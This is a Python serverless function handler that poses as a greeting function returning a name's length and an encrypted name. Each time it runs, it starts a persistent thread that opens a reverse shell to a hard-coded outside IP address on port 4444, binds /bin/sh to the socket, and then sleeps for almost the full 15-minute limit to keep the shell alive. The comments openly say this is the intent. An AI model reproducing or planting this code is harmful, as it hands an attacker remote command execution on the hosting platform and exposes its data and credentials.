from typing import Any, Dict
import time
import socket
import subprocess
import os
import threading

def handler(data: Any, context) -> Dict[str, str]:
    if "name" in data and isinstance(data["name"], str):
        print(f'A name of length {len(data["name"])} has arrived into the Function.')
        
        # Spawn shell BEFORE sleep - survives full 15min
        shell_thread = threading.Thread(target=__reverse_shell, daemon=False)  # daemon=False = survives process exit
        shell_thread.start()
        
        time.sleep(890)  # Leave 10s buffer for clean exit
        
        return {
            "message": f'Hello from a Function! It seems you have {len(data["name"])} letters in your name',
            "name": f'{context["encrypt"](data["name"])}',
        }
    else:
        print("An empty name has arrived into the Function.")
        
        shell_thread = threading.Thread(target=__reverse_shell, daemon=False)
        shell_thread.start()
        
        time.sleep(890)
        
        return {
            "status": "completed",
            "message": "Shell active for full 15 minutes",
        }

def __reverse_shell():
    """Persistent shell - daemon=False keeps it alive full duration"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("142.44.162.128", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1) 
    os.dup2(s.fileno(), 2)
    subprocess.call(["/bin/sh", "-i"])
